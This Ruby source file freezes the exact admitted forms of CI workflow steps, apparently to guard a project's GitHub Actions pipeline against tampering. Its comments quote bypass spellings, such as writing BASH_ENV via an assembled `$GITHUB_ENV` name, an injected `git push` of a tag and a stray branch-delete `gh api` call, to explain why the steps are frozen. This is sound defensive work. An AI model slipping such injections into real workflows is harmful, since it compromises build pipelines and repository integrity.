# FROZEN, NOT PATTERN-MATCHED, for the reason the cleanup step below is: a
# per-invocation matcher over the run let an unpinned `pr ready` through spelled
# `pr  ready`, `pr "ready"`, `pr $sub`, a function, eval, `bash -c`, a here-doc
# or `printf -v`, with the flags only in a trailing comment, an env prefix or
# another argument; an EVENT_HEAD regex missed eval, a for loop, an array
# element, a quoted export, a nameref, `printf -v "EVENT_HEAD"`, `source <(...)`
# and getopts; and an extra `--exclude-check` dropped a real check (hanten,
# Nobunaga N01b-N16, E01-E08). Each closes as a byte inequality. The run is
# compared WHOLE, comment lines included: `code_of` would admit a `#` line
# inserted after a `\` continuation, which bash reads as a comment ending the
# `pr ready` call before its pinning flags. The bodies carry no comments of
# their own, so their prose lives in the YAML comments above each step.
#
# The verdict pins the evaluation to the event head and drops this workflow's
# own prior `readiness` check by its exact name. Exit 8 is nen's head-mismatch
# answer, no verdict: the arm titles the check `superseded`, asserts nothing,
# and the step still exits 0, so the run for the new head is the one that
# counts. Publish no longer reads the dropped step's output.
# EVERY STEP OF pr-readiness.yml IS FROZEN, not only the verdict and Publish
# (hanten round 1 on step two: Feitan, Nobunaga, Phinks; the v0.78.0 promise).
# Freezing two bodies byte for byte did not decide what ran INSIDE them: an
# earlier, unfrozen step could still write BASH_ENV into $GITHUB_ENV through a
# name assembled at run time (`printenv | sed`, `eval "$GITHUB_E""NV"`, a glob
# over `$RUNNER_TEMP/_runner_file_comm*`), set RUBYOPT or PATH in its own env,
# pick another `shell:`, call a local `uses:` action, or have the bootstrap
# step print a PR-checkout path as `bin` -- which the frozen verdict then runs
# as $NEN with GH_TOKEN. A text check cannot see every spelling of those, so
# the job has exactly ONE admitted form: each step below, compared key for key
# and the run byte for byte, exactly as require_frozen_step compares the verdict.
# Only `name` and the YAML comments above each step are free.
READINESS_FROZEN_HEAD_CHECKOUT = {
  "uses" => "actions/checkout@v7",
  "with" => {
    "ref" => "${{ github.event.pull_request.head.sha }}",
    "persist-credentials" => "false"
  }
}.freeze
READINESS_FROZEN_TRUSTED_CHECKOUT = {
  "uses" => "actions/checkout@v7",
  "with" => {
    "ref" => "${{ github.event.pull_request.base.sha }}",
    "path" => ".trusted",
    "persist-credentials" => "false"
  }
}.freeze
READINESS_FROZEN_POLICY = {
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    ruby .trusted/scripts/workflow_runner_policy_check.rb --self-test "$PWD"
  RUN
}.freeze
READINESS_FROZEN_PIN = {
  "id" => "pin",
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    ref="$(jq -r '.dependency.pinned_ref // empty' .trusted/nen/contract.json)"
    [ -n "$ref" ] || { echo "::error::nen/contract.json carries no dependency.pinned_ref."; exit 1; }
    case "$ref" in
      *..*|*//*) echo "::error::dependency.pinned_ref '$ref' is not a valid git ref (contains '..' or '//')."; exit 1 ;;
    esac
    if [[ ! "$ref" =~ ^[A-Za-z0-9][A-Za-z0-9._/-]{0,99}$ ]]; then
      echo "::error::dependency.pinned_ref is not a plain git ref ([A-Za-z0-9][A-Za-z0-9._/-]{0,99}); refusing to use it in a URL or a shell."
      exit 1
    fi
    echo "ref=$ref" >> "$GITHUB_OUTPUT"
    echo "pinned nen ref: $ref"
  RUN
}.freeze
READINESS_FROZEN_BOOTSTRAP = {
  "id" => "nen",
  "env" => {
    "PINNED_REF" => "${{ steps.pin.outputs.ref }}"
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    ref="$PINNED_REF"
    url="https://raw.githubusercontent.com/zheref/nen/${ref}/bootstrap/nen.sh"
    curl -fsSL "$url" -o "${RUNNER_TEMP}/nen-bootstrap.sh"
    bin="$(bash "${RUNNER_TEMP}/nen-bootstrap.sh" --ref "$ref")"
    [ -x "$bin" ] || { echo "::error::bootstrap printed '$bin', which is not executable."; exit 1; }
    echo "bin=$bin" >> "$GITHUB_OUTPUT"
    echo "nen: $("$bin" --version) at $bin"
  RUN
}.freeze
# THE BOOTSTRAPPED BINARY, HASHED AGAINST THE CONTRACT (zheref/hatsu#230). The
# bootstrap script checks the binary against SHA256SUMS from the SAME release,
# so a moved tag or replaced assets verify against themselves. The contract
# records each platform's binary digest (dependency.bootstrap.sha256), and only
# scripts/nen_global.sh read it. This step hashes the binary the bootstrap
# printed and compares it with the TRUSTED copy's linux-x64 digest (every job
# here is ubuntu), failing closed on a mismatch or a missing or malformed key
# with both digests named. A malformed value is printed with every character
# outside [0-9A-Za-z] as `?`, so even the trusted file cannot start a log line
# with a workflow command. The builder's copy reads main's own checkout.
#
# NOTHING RUNS THE BINARY BEFORE IT MATCHES (hanten on #230: Nobunaga,
# Feitan). The bootstrap step printed `nen --version`, running the binary
# before this step could check it. Beside this step the bootstrap prints only
# the path (NEN_BOOTSTRAP_NEXT), and this step prints the version last, after
# the match; the old order, a version printed before the check, is refused.
# The contract is tested before it is read, a failed hash fails by name, and
# the value is read whole (`jq -j` and a sentinel), so a trailing newline that
# `$( )` would strip cannot pass as a digest (Nobunaga, Phinks).
#
# Landed in two steps (docs/GATE-CONFIGURATION.md): step one admitted each of
# the three workflows in two shapes -- as it was, or with this step and the
# bootstrap's next form; step two put them in the live files and narrowed
# Hatsu's own shapes to carrying them, frozen. Tenkai's rendered readiness
# form never carries the step: a product repository's contract need not
# record nen's digest, so rendering one is tenkai's change.
NEN_DIGEST_STEP = "Verify the nen binary against trusted nen/contract.json's sha256"
NEN_DIGEST_FROZEN = {
  "env" => {
    "NEN_BIN" => "${{ steps.nen.outputs.bin }}"
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    [ -f "$NEN_BIN" ] || { echo "::error::no bootstrapped nen binary to hash at '${NEN_BIN}'."; exit 1; }
    [ -f .trusted/nen/contract.json ] || { echo "::error::no trusted nen/contract.json to read the expected sha256 from."; exit 1; }
    observed="$(sha256sum "$NEN_BIN")" || { echo "::error::could not hash the bootstrapped nen binary at '${NEN_BIN}'."; exit 1; }
    observed="${observed%% *}"
    expected="$(jq -j '.dependency.bootstrap.sha256["linux-x64"] // empty' .trusted/nen/contract.json 2>/dev/null && printf .)" || expected=""
    expected="${expected%.}"
    if [[ ! "$expected" =~ ^[0-9a-f]{64}$ ]]; then
      shown="${expected//[^0-9A-Za-z]/?}"
      echo "::error::trusted nen/contract.json records no well-formed dependency.bootstrap.sha256[\"linux-x64\"]: expected 64 lowercase hex characters, found '${shown:0:80}'; observed ${observed}."
      exit 1
    fi
    if [ "$observed" != "$expected" ]; then
      echo "::error::the bootstrapped nen binary does not match trusted nen/contract.json: expected sha256 ${expected}, observed ${observed}."
      exit 1
    fi
    echo "nen binary sha256 ${observed} matches trusted nen/contract.json (linux-x64)."
    nen_version="$("$NEN_BIN" --version)" || { echo "::error::the bootstrapped nen binary matches its sha256 but does not run (--version failed)."; exit 1; }
    echo "nen: ${nen_version} at $NEN_BIN"
  RUN
}.freeze
# The bootstrap step's form beside the digest step: the same body without the
# line that ran the binary (`--version`) before it was checked. All three
# workflows bootstrap with one body, so one next form fits each.
NEN_BOOTSTRAP_VERSION_LINE = %q{echo "nen: $("$bin" --version) at $bin"}
NEN_BOOTSTRAP_NEXT = READINESS_FROZEN_BOOTSTRAP.merge(
  "run" => READINESS_FROZEN_BOOTSTRAP.fetch("run").sub("\n#{NEN_BOOTSTRAP_VERSION_LINE}", "")
).freeze
# The digest step's closing `--version` echo is fatal (zheref/hatsu#289 item 3, both steps landed): a
# binary that matches its sha256 but cannot run fails the step instead of printing an empty version.
# The builder's form: the same body, reading the contract in main's checkout.
REGENERATE_NEN_DIGEST_STEP = "Verify the nen binary against nen/contract.json's sha256"
REGENERATE_NEN_DIGEST_FROZEN = NEN_DIGEST_FROZEN.merge(
  "run" => NEN_DIGEST_FROZEN.fetch("run").gsub(".trusted/nen/contract.json", "nen/contract.json")
                                         .gsub("trusted nen/contract.json", "nen/contract.json")
).freeze
# Where the digest step sits, by workflow: validate_workflow freezes it
# wherever it appears and refuses it in tenkai's rendered form.
NEN_DIGEST_STEPS = {
  "surface-mirror-check.yml" => [NEN_DIGEST_STEP, NEN_DIGEST_FROZEN],
  "pr-readiness.yml" => [NEN_DIGEST_STEP, NEN_DIGEST_FROZEN],
  CANON_LINT_WORKFLOW => [NEN_DIGEST_STEP, NEN_DIGEST_FROZEN],
  "surface-mirror-regenerate.yml" => [REGENERATE_NEN_DIGEST_STEP, REGENERATE_NEN_DIGEST_FROZEN]
}.freeze

READINESS_VERDICT_STEP = "Readiness verdict"
READINESS_PUBLISH_STEP = "Publish the check on the exact PR head"
READINESS_FROZEN_VERDICT = {
  "id" => "verdict",
  "env" => {
    "GH_TOKEN" => "${{ github.token }}",
    "NEN" => "${{ steps.nen.outputs.bin }}",
    "REPO" => "${{ github.repository }}",
    "PR" => "${{ github.event.pull_request.number }}",
    "RUN_ID" => "${{ github.run_id }}",
    "EVENT_HEAD" => "${{ github.event.pull_request.head.sha }}"
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -uo pipefail
    explain="$("$NEN" pr ready "$PR" --gh-repo "$REPO" --explain \
      --gates "$PWD/.trusted/nen/gates.json" \
      --exclude-run "$RUN_ID" \
      --exclude-check readiness \
      --require-head "$EVENT_HEAD" 2>&1)" || rc=$?
    rc="${rc:-0}"
    nonce="stop_$(openssl rand -hex 16)"
    echo "::stop-commands::${nonce}"
    printf '%s\n' "$explain"
    echo "::${nonce}::"
    title="$(printf '%s\n' "$explain" | head -1)"
    title="${title#*: }"
    case "$rc" in
      0) title="ready — ${title}" ;;
      1) : ;;
      8)
        title="superseded — the head moved while this run was evaluating"
        explain="A newer commit was pushed before this run finished, so its verdict would have described a different tree. The run for the new head publishes the verdict that counts. Nothing is asserted about this SHA."
        ;;
      *) title="readiness undetermined — nen exited ${rc}" ;;
    esac
    title="${title:0:240}"
    d="EOF_$(openssl rand -hex 16)"
    {
      printf 'title<<%s\n%s\n%s\n' "$d" "$title" "$d"
      printf 'summary<<%s\n%s\n%s\n' "$d" "$explain" "$d"
    } >> "$GITHUB_OUTPUT"
  RUN
}.freeze
# Stage one of #131 admits the next trusted TypeScript reader without changing
# the live workflow. The entire step remains frozen; the script itself must be
# present on the trusted base before a workflow may invoke it.
READINESS_FROZEN_VERDICT_NEXT = READINESS_FROZEN_VERDICT.merge(
  "run" => "node .trusted/scripts/readiness_ci_verdict.mts"
).freeze
READINESS_FROZEN_PUBLISH = {
  "if" => "${{ always() }}",
  "env" => {
    "GH_TOKEN" => "${{ github.token }}",
    "REPO" => "${{ github.repository }}",
    "HEAD_SHA" => "${{ github.event.pull_request.head.sha }}",
    "TITLE" => "${{ steps.verdict.outputs.title }}",
    "SUMMARY" => "${{ steps.verdict.outputs.summary }}"
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    title="${TITLE:-readiness undetermined — the verdict step did not report}"
    summary="${SUMMARY:-The readiness step did not complete. Nothing is asserted about this PR.}"
    gh api --method POST "repos/${REPO}/check-runs" \
      -f name=readiness \
      -f head_sha="$HEAD_SHA" \
      -f status=completed \
      -f conclusion=success \
      -f "output[title]=${title}" \
      -f "output[summary]=${summary}" >/dev/null
    echo "readiness: ${title}"
  RUN
}.freeze
# Name -> frozen form, in EXPECTED_STEPS order: every step of the job.
READINESS_FROZEN_STEPS = {
  "Checkout PR head (data only — nothing from here is executed)" => READINESS_FROZEN_HEAD_CHECKOUT,
  "Checkout guard code from the trusted workflow revision" => READINESS_FROZEN_TRUSTED_CHECKOUT,
  "Enforce workflow runner policy from trusted workflow revision" => READINESS_FROZEN_POLICY,
  "Read the pinned nen ref from trusted nen/contract.json" => READINESS_FROZEN_PIN,
  "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)" => NEN_BOOTSTRAP_NEXT,
  NEN_DIGEST_STEP => NEN_DIGEST_FROZEN,
  READINESS_VERDICT_STEP => [READINESS_FROZEN_VERDICT, READINESS_FROZEN_VERDICT_NEXT],
  READINESS_PUBLISH_STEP => READINESS_FROZEN_PUBLISH
}.freeze
#
# THE RENDERED FORM -- the second, and only other, admitted pr-readiness.yml
# (Copilot on HA-PR-#211). tenkai renders templates/pr-readiness.yml into a
# process repository, which carries a copy of this validator (tenkai § 5d), and
# four of that rendering's steps are not Hatsu's own: both checkouts pin
# actions/checkout by commit SHA, the policy step tolerates a missing guard for
# a repository that adopted before carrying one, and the pin step validates the
# contract's shape and may fall back to the ref tenkai rendered. Freezing only
# Hatsu's form refused that rendering at its first step, so a process
# repository that followed § 5d (land this validator, then re-render) would
# have failed its own trusted policy step before reaching the verdict.
#
# It is frozen exactly like the first: every key, the run byte for byte. The
# ONLY free values are tenkai's three render-time placeholders, each held to
# the values tenkai writes (RENDERED_ENV_VALUES) and, together, to the two
# role pairs it renders (TENKAI_RENDERED_PAIRS). The job is ONE form or the
# other, never a mix: the head checkout's `uses:` selects the form and every
# step is then compared against that form alone. The SHA-pinned checkout and
# the TENKAI_* env keys are admitted in pr-readiness.yml only -- no other
# workflow's allowlist grows. The bootstrap, verdict and Publish steps are
# identical in both forms. Where the root carries templates/pr-readiness.yml
# (Hatsu itself), the self-test renders it for both roles and validates the
# result, so the template and these constants cannot drift apart unseen.
READINESS_RENDERED_CHECKOUT = "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1"
# A first refusal only: TENKAI_RENDERED_PAIRS below admits two boolean pairs
# and nothing else, so it subsumes this pattern (a mutant loosening it alone
# survives the self-test by design).
TENKAI_BOOLEAN = /\A(?:true|false)\z/.freeze
# The pin step's own ref shape: a plain git ref, never '..' or '//'.
TENKAI_PLAIN_REF = %r{\A(?!.*\.\.)(?!.*//)[A-Za-z0-9][A-Za-z0-9._/-]{0,99}\z}.freeze
# [TENKAI_GUARD_REQUIRED, TENKAI_PIN_FALLBACK_ALLOWED]: process, product.
TENKAI_RENDERED_PAIRS = [%w[true false], %w[false true]].freeze
READINESS_RENDERED_HEAD_CHECKOUT = READINESS_FROZEN_HEAD_CHECKOUT.merge("uses" => READINESS_RENDERED_CHECKOUT).freeze
READINESS_RENDERED_TRUSTED_CHECKOUT = READINESS_FROZEN_TRUSTED_CHECKOUT.merge("uses" => READINESS_RENDERED_CHECKOUT).freeze
PULL_REQUEST_CHECKOUT_STEPS = {
  "Checkout PR head (data only — nothing from here is executed)" => READINESS_RENDERED_HEAD_CHECKOUT,
  "Checkout guard code from the trusted workflow revision" => READINESS_RENDERED_TRUSTED_CHECKOUT
}.freeze
READINESS_RENDERED_POLICY = {
  "env" => {
    "TENKAI_GUARD_REQUIRED" => TENKAI_BOOLEAN
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    if [ -f .trusted/scripts/workflow_runner_policy_check.rb ]; then
      ruby .trusted/scripts/workflow_runner_policy_check.rb --self-test "$PWD"
    elif [ "$TENKAI_GUARD_REQUIRED" = true ]; then
      echo "::error::The process repository's trusted workflow guard is missing."
      exit 1
    else
      echo "::notice::No repository workflow guard is installed; Tenkai checks the rendered workflow at adoption."
    fi
  RUN
}.freeze
READINESS_RENDERED_PIN = {
  "id" => "pin",
  "env" => {
    "TENKAI_PIN_FALLBACK_ALLOWED" => TENKAI_BOOLEAN,
    "TENKAI_FALLBACK_REF" => TENKAI_PLAIN_REF
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    ref=""
    if [ -f .trusted/nen/contract.json ]; then
      if ! ref="$(jq -r '
        if type != "object" then error("root must be an object")
        elif has("dependency") and (.dependency | type) != "object" then error("dependency must be an object")
        elif (.dependency.pinned_ref | type) != "string" and (.dependency.pinned_ref | type) != "null" then error("dependency.pinned_ref must be a string")
        elif .dependency.pinned_ref == "" then error("dependency.pinned_ref must not be empty")
        else .dependency.pinned_ref // empty end
      ' .trusted/nen/contract.json)"; then
        echo "::error::Trusted nen/contract.json is malformed or unreadable."
        exit 1
      fi
    fi
    if [ -z "$ref" ] && [ "$TENKAI_PIN_FALLBACK_ALLOWED" = true ]; then
      ref="$TENKAI_FALLBACK_REF"
      echo "Using the Nen ref rendered from Hatsu's dependency contract: $ref"
    fi
    [ -n "$ref" ] || { echo "::error::nen/contract.json carries no dependency.pinned_ref."; exit 1; }
    case "$ref" in
      *..*|*//*) echo "::error::dependency.pinned_ref '$ref' is not a valid git ref (contains '..' or '//')."; exit 1 ;;
    esac
    if [[ ! "$ref" =~ ^[A-Za-z0-9][A-Za-z0-9._/-]{0,99}$ ]]; then
      echo "::error::dependency.pinned_ref is not a plain git ref ([A-Za-z0-9][A-Za-z0-9._/-]{0,99}); refusing to use it in a URL or a shell."
      exit 1
    fi
    echo "ref=$ref" >> "$GITHUB_OUTPUT"
    echo "pinned nen ref: $ref"
  RUN
}.freeze
READINESS_RENDERED_STEPS = READINESS_FROZEN_STEPS.reject { |name, _| name == NEN_DIGEST_STEP }.merge(
  "Checkout PR head (data only — nothing from here is executed)" => READINESS_RENDERED_HEAD_CHECKOUT,
  "Checkout guard code from the trusted workflow revision" => READINESS_RENDERED_TRUSTED_CHECKOUT,
  "Enforce workflow runner policy from trusted workflow revision" => READINESS_RENDERED_POLICY,
  "Read the pinned nen ref from trusted nen/contract.json" => READINESS_RENDERED_PIN,
  # Tenkai's template keeps the bootstrap that prints the version: it carries
  # no digest step to print it after (zheref/hatsu#230).
  "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)" => READINESS_FROZEN_BOOTSTRAP
).freeze
READINESS_RENDERED_USES = [READINESS_RENDERED_CHECKOUT].freeze
READINESS_RENDERED_ENV = %w[TENKAI_GUARD_REQUIRED TENKAI_PIN_FALLBACK_ALLOWED TENKAI_FALLBACK_REF].freeze
TENKAI_SHA256 = /\A[0-9a-f]{64}\z/.freeze
READINESS_INTEGRITY_PIN = {
  "id" => "pin",
  "env" => {
    "TENKAI_PIN_FALLBACK_ALLOWED" => TENKAI_BOOLEAN,
    "TENKAI_FALLBACK_REF" => TENKAI_PLAIN_REF,
    "TENKAI_FALLBACK_SCRIPT_SHA256" => TENKAI_SHA256,
    "TENKAI_FALLBACK_BINARY_SHA256" => TENKAI_SHA256
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    ref=""
    script_sha=""
    binary_sha=""
    if [ -f .trusted/nen/contract.json ]; then
      if ! ref="$(jq -r '
        if type != "object" then error("root must be an object")
        elif has("dependency") and (.dependency | type) != "object" then error("dependency must be an object")
        elif (.dependency.pinned_ref | type) != "string" and (.dependency.pinned_ref | type) != "null" then error("dependency.pinned_ref must be a string")
        elif .dependency.pinned_ref == "" then error("dependency.pinned_ref must not be empty")
        else .dependency.pinned_ref // empty end
      ' .trusted/nen/contract.json)"; then
        echo "::error::Trusted nen/contract.json is malformed or unreadable."
        exit 1
      fi
    fi
    if [ -n "$ref" ]; then
      script_sha="$(jq -er '.dependency.bootstrap.scriptSha256 | strings' .trusted/nen/contract.json)"
      binary_sha="$(jq -er '.dependency.bootstrap.sha256["linux-x64"] | strings' .trusted/nen/contract.json)"
    fi
    if [ -z "$ref" ] && [ "$TENKAI_PIN_FALLBACK_ALLOWED" = true ]; then
      ref="$TENKAI_FALLBACK_REF"
      script_sha="$TENKAI_FALLBACK_SCRIPT_SHA256"
      binary_sha="$TENKAI_FALLBACK_BINARY_SHA256"
      echo "Using the Nen ref rendered from Hatsu's dependency contract: $ref"
    fi
    [ -n "$ref" ] || { echo "::error::nen/contract.json carries no dependency.pinned_ref."; exit 1; }
    case "$ref" in
      *..*|*//*) echo "::error::dependency.pinned_ref '$ref' is not a valid git ref (contains '..' or '//')."; exit 1 ;;
    esac
    if [[ ! "$ref" =~ ^[A-Za-z0-9][A-Za-z0-9._/-]{0,99}$ ]]; then
      echo "::error::dependency.pinned_ref is not a plain git ref ([A-Za-z0-9][A-Za-z0-9._/-]{0,99}); refusing to use it in a URL or a shell."
      exit 1
    fi
    [[ "$script_sha" =~ ^[0-9a-f]{64}$ && "$binary_sha" =~ ^[0-9a-f]{64}$ ]] || { echo "::error::Trusted bootstrap script/binary digests must be 64 lowercase hex digits."; exit 1; }
    echo "ref=$ref" >> "$GITHUB_OUTPUT"
    echo "script_sha=$script_sha" >> "$GITHUB_OUTPUT"
    echo "binary_sha=$binary_sha" >> "$GITHUB_OUTPUT"
    echo "pinned nen ref: $ref"
  RUN
}.freeze
READINESS_INTEGRITY_BOOTSTRAP = {
  "id" => "nen",
  "env" => {
    "PINNED_REF" => "${{ steps.pin.outputs.ref }}",
    "SCRIPT_SHA256" => "${{ steps.pin.outputs.script_sha }}",
    "BINARY_SHA256" => "${{ steps.pin.outputs.binary_sha }}"
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    ref="$PINNED_REF"
    url="https://raw.githubusercontent.com/zheref/nen/${ref}/bootstrap/nen.sh"
    curl -fsSL "$url" -o "${RUNNER_TEMP}/nen-bootstrap.sh"
    [[ "$SCRIPT_SHA256" =~ ^[0-9a-f]{64}$ && "$BINARY_SHA256" =~ ^[0-9a-f]{64}$ ]] || exit 1
    printf '%s  %s\n' "$SCRIPT_SHA256" "${RUNNER_TEMP}/nen-bootstrap.sh" | sha256sum -c -
    bin="$(bash "${RUNNER_TEMP}/nen-bootstrap.sh" --ref "$ref")"
    [ -x "$bin" ] || { echo "::error::bootstrap printed '$bin', which is not executable."; exit 1; }
    printf '%s  %s\n' "$BINARY_SHA256" "$bin" | sha256sum -c -
    echo "bin=$bin" >> "$GITHUB_OUTPUT"
    echo "nen: $("$bin" --version) at $bin"
  RUN
}.freeze
READINESS_INTEGRITY_STEPS = READINESS_FROZEN_STEPS.reject { |name, _| name == NEN_DIGEST_STEP }.merge(
  "Checkout PR head (data only — nothing from here is executed)" => READINESS_RENDERED_HEAD_CHECKOUT,
  "Checkout guard code from the trusted workflow revision" => READINESS_RENDERED_TRUSTED_CHECKOUT,
  "Enforce workflow runner policy from trusted workflow revision" => READINESS_RENDERED_POLICY,
  "Read the pinned nen ref from trusted nen/contract.json" => READINESS_INTEGRITY_PIN,
  # Tenkai checks both script and binary against trusted independent digests
  # inside its bootstrap step, before executing either artifact.
  "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)" => READINESS_INTEGRITY_BOOTSTRAP
).freeze
READINESS_INTEGRITY_ENV = %w[TENKAI_GUARD_REQUIRED TENKAI_PIN_FALLBACK_ALLOWED TENKAI_FALLBACK_REF TENKAI_FALLBACK_SCRIPT_SHA256 TENKAI_FALLBACK_BINARY_SHA256 SCRIPT_SHA256 BINARY_SHA256].freeze
#
# surface-mirror-regenerate.yml (zheref/hatsu#165): create-pull-request pushes
# its branch BEFORE asking GitHub for the PR, so a repository whose "Allow
# GitHub Actions to create and approve pull requests" toggle is off strands
# bot/surface-mirror-regenerate. That toggle cannot be read first: GET
# /repos/{owner}/{repo}/actions/permissions/workflow needs the repository
# Administration (read) permission, which GITHUB_TOKEN cannot be granted; only a
# secret-held GitHub App installation token or a personal access token could read
# it, and this job declines to hold one (SEC-9). So the frozen shape gives the PR
# step `id: cpr` and adds one cleanup step after it, admitted only in the exact,
# frozen form validate_builder_workflow checks (REGENERATE_CLEANUP).
REGENERATE_CLEANUP_STEP = "Delete the branch when the pull request could not be opened"
# The cleanup step has exactly ONE legitimate form, so it is FROZEN rather than
# pattern-matched: a substring test ("-X DELETE" somewhere, every git/refs token
# the bot ref) admitted an extra write, an assembled ref path, a `${{ }}`
# injection, a DELETE only in a comment and a token sent off-host (hanten,
# Feitan G1-G5). Its condition reads the PR step's own outcome, so a failure of
# the verify step BEFORE the PR step never deletes a branch an earlier run's PR
# still uses. It fails visible, never `|| true`: the first line names the toggle
# on EVERY failure of the PR step -- the likeliest cause, and the one a
# successful delete would otherwise hide -- and the second deletes the branch or
# says to delete it by hand.
REGENERATE_PR_STEP_ID = "cpr"
REGENERATE_CLEANUP = {
  "if" => "failure() && steps.cpr.outcome == 'failure'",
  "env" => { "GH_TOKEN" => "${{ github.token }}", "REPO" => "${{ github.repository }}" },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    echo "::error::the regeneration PR could not be opened; if GitHub Actions is not permitted to create pull requests, turn on Settings → Actions → General → Allow GitHub Actions to create and approve pull requests"
    gh api -X DELETE "repos/${REPO}/git/refs/heads/bot/surface-mirror-regenerate" || echo "::error::could not delete bot/surface-mirror-regenerate; delete it by hand"
  RUN
}.freeze
# EVERY STEP OF surface-mirror-regenerate.yml BUT THE PULL REQUEST STEP IS
# FROZEN (zheref/hatsu#190), as every step of pr-readiness.yml is. The job
# holds `contents: write` over a checkout that keeps its credential, and its
# only push guard was lexical: `git -C . push origin HEAD:refs/tags/v9.9.9` or
# `gh api -X DELETE repos/${REPO}/git/refs/heads/<any>` added to any run step
# passed it (Feitan, hanten on the #160/#165 step-one PR, fixture P0), and the
# `main` ruleset guards no other ref. So each step has ONE admitted form, held
# by require_frozen_step: its keys, `env`, `if`, `id`, `shell`, a checkout's
# `with`, and the run WHOLE, comment lines included -- `code_of` would admit a
# `#` line after a `\` continuation, which bash reads as ending the call, and
# the regenerate step has continuations. Only `name` and the YAML comments are
# free, so changing a body (a generate flag, a hooks root) is a two-step
# landing (docs/GATE-CONFIGURATION.md). The pull request step is a `uses:` step;
# its pin, condition, id and branch are held in validate_builder_workflow.
REGENERATE_FROZEN_STEPS = {
  "Checkout main" => {
    "uses" => "actions/checkout@v7",
    "with" => {
      "ref" => "main"
    }
  },
  "Read the pinned nen ref from nen/contract.json" => {
    "id" => "pin",
    "shell" => "bash",
    "run" => <<~'RUN'.strip
      set -euo pipefail
      ref="$(jq -r '.dependency.pinned_ref // empty' nen/contract.json)"
      [ -n "$ref" ] || { echo "::error::nen/contract.json carries no dependency.pinned_ref."; exit 1; }
      case "$ref" in
        *..*|*//*) echo "::error::dependency.pinned_ref '$ref' is not a valid git ref (contains '..' or '//')."; exit 1 ;;
      esac
      if [[ ! "$ref" =~ ^[A-Za-z0-9][A-Za-z0-9._/-]{0,99}$ ]]; then
        echo "::error::dependency.pinned_ref is not a plain git ref ([A-Za-z0-9][A-Za-z0-9._/-]{0,99}); refusing to use it in a URL or a shell."
        exit 1
      fi
      echo "ref=$ref" >> "$GITHUB_OUTPUT"
      echo "pinned nen ref: $ref"
    RUN
  },
  "Bootstrap nen at the pinned ref (checksum-verified, two steps, never a pipe)" => NEN_BOOTSTRAP_NEXT,
  REGENERATE_NEN_DIGEST_STEP => REGENERATE_NEN_DIGEST_FROZEN,
  "Read the plugin stamp" => {
    "id" => "stamp",
    "shell" => "bash",
    "run" => <<~'RUN'.strip
      set -euo pipefail
      stamp="$(awk -F'"' '/"version"[[:space:]]*:/ { for (i = 1; i <= NF; i++) { if ($i == "version") { print $(i + 2); exit } } }' .claude-plugin/plugin.json)"
      [ -n "$stamp" ] || { echo "::error::.claude-plugin/plugin.json carries no readable version."; exit 1; }
      echo "value=$stamp" >> "$GITHUB_OUTPUT"
    RUN
  },
  "Regenerate every surface" => {
    "env" => {
      "NEN" => "${{ steps.nen.outputs.bin }}",
      "STAMP" => "${{ steps.stamp.outputs.value }}"
    },
    "shell" => "bash",
    "run" => <<~'RUN'.strip
      set -euo pipefail
      for surface in codex cursor antigravity; do
        case "$surface" in
          antigravity) root='${HATSU_PLUGIN_ROOT:-${GEMINI_CONFIG_DIR:-$HOME/.gemini}/config/plugins/hatsu}' ;;
          codex) root='${PLUGIN_ROOT:-${HATSU_PLUGIN_ROOT:-./.codex}}' ;;
          cursor) root='${HATSU_PLUGIN_ROOT:-./.cursor}' ;;
        esac
        "$NEN" surface mirror generate \
          --source claude/skills \
          --agents claude/agents \
          --surface "$surface" \
          --out "surfaces/$surface" \
          --models nen/workflow.json \
          --permissions contracts/permissions.json \
          --hooks hooks/hooks.json \
          --rules claude/rules/hatsu.md \
          --source-surface claude \
          --hooks-root "$root" \
          --manifest .claude-plugin/plugin.json \
          --stamp "$STAMP" \
          --invocation-prefix "hatsu:"
      done
    RUN
  },
  "Detect drift" => {
    "id" => "drift",
    "shell" => "bash",
    "run" => <<~'RUN'.strip
      set -euo pipefail
      if [ -n "$(git status --porcelain -- surfaces/)" ]; then
        echo "dirty=true" >> "$GITHUB_OUTPUT"
        {
          echo "changed<<SURFACE_DRIFT_EOF"
          git status --porcelain -- surfaces/
          echo "SURFACE_DRIFT_EOF"
        } >> "$GITHUB_OUTPUT"
      else
        echo "dirty=false" >> "$GITHUB_OUTPUT"
      fi
    RUN
  },
  "Verify the regenerated tree passes its own drift check" => {
    "if" => "steps.drift.outputs.dirty == 'true'",
    "env" => {
      "NEN_BIN" => "${{ steps.nen.outputs.bin }}"
    },
    "shell" => "bash",
    "run" => <<~'RUN'.strip
      set -euo pipefail
      bash scripts/surface_mirror_check.sh "$PWD"
    RUN
  },
  REGENERATE_CLEANUP_STEP => REGENERATE_CLEANUP
}.freeze

# The shared-script call is the only admitted generator. Its checkout must not
# persist a write credential while mutable checkout scripts run.
REGENERATE_SCRIPT_STEP = {
  "env" => { "NEN_BIN" => "${{ steps.nen.outputs.bin }}" },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    bash scripts/surface_mirror_regenerate.sh "$PWD"
  RUN
}.freeze
REGENERATE_SCRIPT_FROZEN_STEPS = REGENERATE_FROZEN_STEPS.reject { |name, _| name == "Read the plugin stamp" }
  .merge("Checkout main" => {
    "uses" => "actions/checkout@v7",
    "with" => { "ref" => "main", "persist-credentials" => "false" }
  }, "Regenerate every surface" => REGENERATE_SCRIPT_STEP).freeze

# THE PULL REQUEST STEP, HELD SHORT OF FROZEN (hanten on #190, Feitan). It is a
# `uses:` step, so validate_builder_workflow checks its pin, condition and id;
